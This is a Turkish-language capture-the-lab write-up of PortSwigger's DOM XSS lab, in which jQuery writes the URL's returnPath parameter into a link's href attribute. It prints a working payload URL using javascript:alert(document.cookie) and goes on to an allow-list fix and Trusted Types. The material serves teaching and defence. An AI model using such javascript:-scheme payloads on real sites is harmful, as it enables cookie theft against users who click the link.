---
title: "DOM XSS in jQuery anchor href attribute sink using location.search source"
short_title: "DOM XSS · jQuery href"
slug: dom-xss-jquery-href
order: 7
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, dom-xss, jquery, javascript-protocol, owasp-a03]
description: "Geri bildirim sayfasındaki 'Back' bağlantısının href özniteliği, URL parametresinden gelen değerle jQuery aracılığıyla dolduruluyor; javascript: protokolü ile kod çalıştırılabiliyor."
tldr:
  vuln: "`returnPath` parametresinde DOM-based XSS (jQuery `.attr('href')` sink, `location.search` source)"
  impact: "Kullanıcı bağlantıya tıkladığında tarayıcısında keyfi JavaScript çalıştırma; çerez hırsızlığı dahil"
  root_cause: "URL parametresi doğrulanmadan `href` özniteliğine yazılıyor; `javascript:` protokolü engellenmiyor"
  fix: "Girdinin yalnızca beklenen URL şemasıyla (`https:`) başladığını doğrulamak; izin listesi yaklaşımı"
---

## Senaryo

Uygulamanın geri bildirim (feedback) sayfasında bir "Back" bağlantısı bulunuyor. Bu bağlantının `href` özniteliği, URL'deki `returnPath` parametresinden jQuery aracılığıyla dolduruluyor. Hedef, `alert(document.cookie)` çağıran bir DOM XSS saldırısı gerçekleştirmek.

## Keşif

Geri bildirim sayfası şu URL ile yükleniyor:

```http
GET /feedback?returnPath=/ HTTP/2
Host: <lab-id>.web-security-academy.net
```

Sayfa kaynağında "Back" bağlantısı ve ilgili JavaScript:

```html
<a id="backLink">Back</a>
```

```javascript
$(function() {
    $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```

Dikkat edilmesi gereken nokta: HTML'deki `<a>` etiketinde `href` özniteliği yok. Öznitelik tamamen JavaScript tarafından ekleniyor.

## Analiz

Kod akışı:

1. `$(function() { ... })` — sayfa yüklendiğinde çalışır (jQuery'nin `DOMContentLoaded` kısayolu).
2. `(new URLSearchParams(window.location.search)).get('returnPath')` — URL'den `returnPath` değerini okur (**source**: `location.search`).
3. `$('#backLink').attr("href", ...)` — okunan değeri "Back" bağlantısının `href` özniteliğine yazar (**sink**: jQuery `.attr("href")`).

`?returnPath=/` olduğunda sonuç:

```html
<a id="backLink" href="/">Back</a>
```

Bu lab'da öncekilerden farklı olarak sayfaya HTML enjekte edilmiyor. Kontrol edilen şey bir `<a>` etiketinin `href` özniteliği. Tarayıcılar `href` özniteliğinde birden fazla protokolü tanır:

| Protokol | Davranış |
|---|---|
| `https://example.com` | Sayfaya git |
| `mailto:a@b.com` | E-posta uygulamasını aç |
| `javascript:kod()` | JavaScript kodunu çalıştır |

Girdi doğrulanmadığı için `javascript:` protokolü ile kod çalıştırılabilir.

## İstismar

URL'deki `returnPath` parametresine `javascript:` protokolü ile payload verilir:

```text
https://<lab-id>.web-security-academy.net/feedback?returnPath=javascript:alert(document.cookie)
```

Sayfa yüklendiğinde JavaScript çalışır ve "Back" bağlantısının `href`'i şu hale gelir:

```html
<a id="backLink" href="javascript:alert(document.cookie)">Back</a>
```

Kullanıcı "Back" bağlantısına tıkladığında tarayıcı `javascript:` protokolünü tanır ve `alert(document.cookie)` ifadesini çalıştırır.

> **NOT** Bu saldırı kullanıcı etkileşimi (tıklama) gerektirir. Önceki lab'lardaki `document.write` ve `innerHTML` saldırıları sayfa yüklendiğinde otomatik olarak tetikleniyordu. Gerçek senaryolarda tıklama gerektiren saldırılar sosyal mühendislikle birleştirilir.
{: .note }

## Kök neden

Uygulama `returnPath` parametresinden gelen değeri herhangi bir şema doğrulaması yapmadan `href` özniteliğine yazıyor. `javascript:`, `data:` ve `vbscript:` gibi tehlikeli protokoller engellenmiyor.

```javascript
// Zafiyetli: gelen değer doğrudan href'e yazılıyor
$('#backLink').attr("href", userInput);
```

## Düzeltme

`href` özniteliğine yazılacak değer bir izin listesiyle doğrulanmalı. Yalnızca beklenen şemalar kabul edilmeli:

```javascript
$(function() {
    var returnPath = (new URLSearchParams(window.location.search)).get('returnPath');
    // Yalnızca göreceli yollar ve https şemasını kabul et
    if (returnPath && (returnPath.startsWith('/') || returnPath.startsWith('https://'))) {
        $('#backLink').attr("href", returnPath);
    } else {
        $('#backLink').attr("href", "/");
    }
});
```

Ek savunma:

- **Trusted Types** API'si, DOM sink'lerine yazılan değerleri zorunlu olarak bir politikadan geçirir ve `javascript:` gibi tehlikeli değerleri engeller.
- Mümkünse `returnPath` değeri sunucu tarafında da doğrulanmalı; açık yönlendirme (open redirect) zafiyetlerini de önler.

## Çıkarımlar

- DOM XSS yalnızca HTML enjeksiyonu değildir. `href`, `src`, `action` gibi URL kabul eden özniteliklerde `javascript:` protokolü ayrı bir saldırı vektörüdür.
- jQuery'nin `.attr()` metodu tıpkı doğrudan DOM erişimi gibi tehlikelidir; jQuery kullanmak otomatik güvenlik sağlamaz.
- Sink türü payload'ı belirler: HTML sink'leri → HTML etiketleri; URL sink'leri → `javascript:` protokolü.
